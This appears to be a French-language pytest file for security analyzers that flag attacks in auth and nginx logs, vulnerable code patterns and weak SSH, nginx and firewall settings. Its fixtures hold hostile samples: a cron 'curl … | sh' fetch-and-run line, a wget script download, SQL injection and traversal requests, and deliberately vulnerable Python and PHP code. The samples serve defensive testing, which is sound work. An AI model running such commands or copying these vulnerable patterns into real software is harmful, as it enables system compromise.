"""Tests des analyseurs déterministes (aucun appel réseau)."""
from backend.skills.code_audit.skill import parse_manifest, scan
from backend.skills.log_analyst.skill import analyze

AUTH_LOG = "\n".join(
    [f"Nov 10 03:1{i}:01 srv sshd[100]: Failed password for invalid user admin from 203.0.113.7 port 4{i}000 ssh2"
     for i in range(6)]
    + ["Nov 10 03:17:01 srv sshd[100]: Failed password for root from 203.0.113.7 port 50000 ssh2",
       "Nov 10 03:18:02 srv sshd[101]: Accepted password for root from 203.0.113.7 port 50001 ssh2",
       "Nov 10 03:19:00 srv sshd[102]: Accepted publickey for elie from 192.168.1.20 port 50100 ssh2",
       "Nov 10 03:20:00 srv sudo:     root : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/wget http://x/y.sh",
       "Nov 10 03:21:00 srv CRON[9]: (root) CMD (curl -s http://198.51.100.9/a | sh)"])

NGINX_LOG = "\n".join([
    '198.51.100.4 - - [10/Nov/2026:10:00:00 +0000] "GET /index.html HTTP/1.1" 200 512 "-" "Mozilla/5.0"',
    '198.51.100.4 - - [10/Nov/2026:10:00:01 +0000] "GET /about HTTP/1.1" 200 400 "-" "Mozilla/5.0"',
    '203.0.113.9 - - [10/Nov/2026:10:01:00 +0000] "GET /item?id=1%27%20OR%20%271 HTTP/1.1" 500 0 "-" "sqlmap/1.7"',
    '203.0.113.9 - - [10/Nov/2026:10:01:01 +0000] "GET /../../etc/passwd HTTP/1.1" 400 0 "-" "sqlmap/1.7"',
    '203.0.113.50 - - [10/Nov/2026:10:02:00 +0000] "GET /.env HTTP/1.1" 200 90 "-" "curl/8.0"',
    '203.0.113.50 - - [10/Nov/2026:10:02:05 +0000] "GET /wp-login.php HTTP/1.1" 404 0 "-" "curl/8.0"',
])


def titles(result):
    return [f["title"] for f in result["findings"]]


def test_auth_log_bruteforce_then_success():
    out = analyze(AUTH_LOG)
    assert out["log_type"] == "auth"
    assert out["findings"][0]["severity"] == "critical"
    assert "RÉUSSIE après force brute" in out["findings"][0]["title"]
    assert any("Force brute SSH depuis 203.0.113.7" in t for t in titles(out))
    assert any("cron/shell" in t for t in titles(out))
    assert out["iocs"]["ips"] == ["203.0.113.7"]
    assert out["stats"]["failed_logins"] == 7 and out["stats"]["successful_logins"] == 2
    # la connexion légitime par clé depuis le LAN ne déclenche rien
    assert not any("192.168.1.20" in t for t in titles(out))


def test_nginx_log_attacks():
    out = analyze(NGINX_LOG)
    assert out["log_type"] == "nginx"
    t = titles(out)
    assert "Injection SQL" in t and "Traversée de répertoire" in t
    assert "Recherche de fichiers sensibles" in t
    assert any("Scanner automatisé depuis 203.0.113.9" in x for x in t)
    assert out["findings"][0]["title"] == "Requêtes d'attaque ayant reçu un code 2xx"   # /.env en 200
    assert out["iocs"]["ips"] == ["203.0.113.50", "203.0.113.9"]
    assert out["stats"]["parsed_requests"] == 6


def test_clean_log_has_no_findings():
    clean = "\n".join(
        f'198.51.100.{i} - - [10/Nov/2026:10:00:0{i} +0000] "GET /page{i} HTTP/1.1" 200 512 "-" "Mozilla/5.0"'
        for i in range(5))
    assert analyze(clean)["findings"] == []


VULN_CODE = '''
import os, pickle, hashlib, requests, subprocess
API_KEY = "sk-live-9f8a7b6c5d4e3f2a1b0c"
aws = "AKIAIOSFODNN7EXAMPLE"
def user(db, name):
    db.execute("SELECT * FROM users WHERE name = '" + name + "'")
    db.execute(f"SELECT * FROM users WHERE id = {name}")
def run(cmd):
    os.system("ping " + cmd)
    subprocess.run(cmd, shell=True)
    return eval(cmd)
def load(blob):
    return pickle.loads(blob)
def h(p):
    return hashlib.md5(p.encode()).hexdigest()
r = requests.get("https://internal", verify=False)
app.run(debug=True, host="0.0.0.0")
'''

SAFE_CODE = '''
import hashlib, os, subprocess
API_KEY = os.environ["API_KEY"]
def user(db, name):
    db.execute("SELECT * FROM users WHERE name = ?", (name,))
def run(args):
    subprocess.run(["ping", "-c", "1", args], check=True)
def h(p):
    return hashlib.sha256(p).hexdigest()
# os.system("exemple en commentaire")
password = ""
'''


def test_scan_finds_vulnerabilities():
    out = scan(VULN_CODE)
    rules = {f["rule"] for f in out["findings"]}
    assert {"SQLI", "CMDI", "EVAL", "DESER", "WEAK_HASH", "TLS_OFF", "DEBUG_ON",
            "SECRET_AWS", "SECRET_GENERIC", "BIND_ALL"} <= rules
    assert out["findings"][0]["severity"] == "critical"
    sqli_lines = [f["line"] for f in out["findings"] if f["rule"] == "SQLI"]
    assert sqli_lines == [6, 7]


def test_scan_masks_secrets():
    out = scan(VULN_CODE)
    dumped = str(out)
    assert "9f8a7b6c5d4e3f2a1b0c" not in dumped and "AKIAIOSFODNN7EXAMPLE" not in dumped


def test_scan_safe_code_is_clean():
    assert scan(SAFE_CODE)["findings"] == []


def test_scan_js_and_php():
    js = 'el.innerHTML = "<b>" + userInput;\nconst t = Math.random();\nel.innerHTML = "<b>fixe</b>";'
    assert [f["line"] for f in scan(js)["findings"] if f["rule"] == "XSS"] == [1]
    php = '<?php $r = mysqli_query($c, "SELECT * FROM t WHERE id=" . $_GET["id"]); echo $_GET["q"]; include($_GET["p"]);'
    assert {"SQLI", "XSS", "PATH"} <= {f["rule"] for f in scan(php)["findings"]}


def test_parse_manifest():
    pinned, skipped = parse_manifest("django==3.2.0\nrequests>=2.0  # x\n-r base.txt\nflask[async]==2.0.1\n", "pypi")
    assert pinned == [("django", "3.2.0"), ("flask", "2.0.1")] and skipped == ["requests>=2.0"]
    pinned, skipped = parse_manifest('{"dependencies": {"lodash": "^4.17.20", "x": "latest"}}', "npm")
    assert pinned == [("lodash", "4.17.20")] and skipped == ["x@latest"]


# --- HARDENING ---------------------------------------------------------------
from backend.skills.hardening.skill import audit  # noqa: E402

WEAK_SSH = """
# sshd_config
Port 22
PermitRootLogin yes
PasswordAuthentication yes
PermitEmptyPasswords yes
X11Forwarding yes
Ciphers aes128-cbc,aes256-ctr
"""
HARD_SSH = """
Protocol 2
PermitRootLogin no
PasswordAuthentication no
PermitEmptyPasswords no
MaxAuthTries 3
LoginGraceTime 30
ClientAliveInterval 300
X11Forwarding no
AllowTcpForwarding no
AllowGroups ssh-users
LogLevel VERBOSE
Ciphers chacha20-poly1305@openssh.com,aes256-gcm@openssh.com
"""
WEAK_NGINX = """
server {
    listen 80;
    listen 443 ssl;
    server_name exemple.test;
    ssl_protocols TLSv1 TLSv1.1 TLSv1.2;
    ssl_ciphers HIGH:RC4:!aNULL;
    autoindex on;
    location /static { alias /var/www/static/; }
}
"""
IPTABLES = """
*filter
:INPUT ACCEPT [0:0]
:FORWARD ACCEPT [0:0]
:OUTPUT ACCEPT [0:0]
-A INPUT -p tcp -m tcp --dport 22 -j ACCEPT
-A INPUT -p tcp -m tcp --dport 3306 -j ACCEPT
-A INPUT -s 10.0.0.0/8 -p tcp -m tcp --dport 6379 -j ACCEPT
COMMIT
"""
UFW = """Status: active
Default: allow (incoming), allow (outgoing), disabled (routed)
To                         Action      From
22/tcp                     ALLOW IN    Anywhere
27017                      ALLOW IN    Anywhere
443/tcp                    ALLOW IN    Anywhere
"""


def htitles(text, kind="auto"):
    out = audit(text, kind)
    return out, [f["title"] for f in out["findings"]]


def test_weak_ssh():
    out, t = htitles(WEAK_SSH)
    assert out["kind"] == "ssh" and out["findings"][0]["severity"] == "critical"
    assert "Mots de passe vides acceptés" in t and "Connexion root directe autorisée" in t
    assert "Authentification par mot de passe active" in t and "Algorithmes faibles dans Ciphers" in t
    cipher = next(f for f in out["findings"] if "Ciphers" in f["title"])
    assert cipher["current"] == "aes128-cbc"          # aes256-ctr n'est pas signalé


def test_hardened_ssh_is_clean():
    out, t = htitles(HARD_SSH, "ssh")
    assert t == []


def test_weak_nginx():
    out, t = htitles(WEAK_NGINX)
    assert out["kind"] == "nginx"
    for expected in ("Protocoles TLS obsolètes activés", "Suites de chiffrement faibles",
                     "Listing de répertoires activé", "HTTP servi sans redirection vers HTTPS",
                     "En-tête Strict-Transport-Security absent", "Traversée de chemin via alias (off-by-slash)"):
        assert expected in t
    assert next(f for f in out["findings"] if "Suites" in f["title"])["current"] == "RC4"   # !aNULL ignoré


def test_iptables():
    out, t = htitles(IPTABLES)
    assert out["kind"] == "firewall"
    assert "iptables : politique INPUT à ACCEPT" in t
    assert "MySQL (port 3306) ouvert à tout Internet" in t and "SSH (port 22) ouvert à tout Internet" in t
    assert not any("Redis" in x for x in t)          # restreint à 10.0.0.0/8


def test_ufw():
    out, t = htitles(UFW)
    assert "UFW : politique entrante permissive" in t
    assert "MongoDB (port 27017) ouvert à tout Internet" in t
    assert not any("443" in x for x in t)
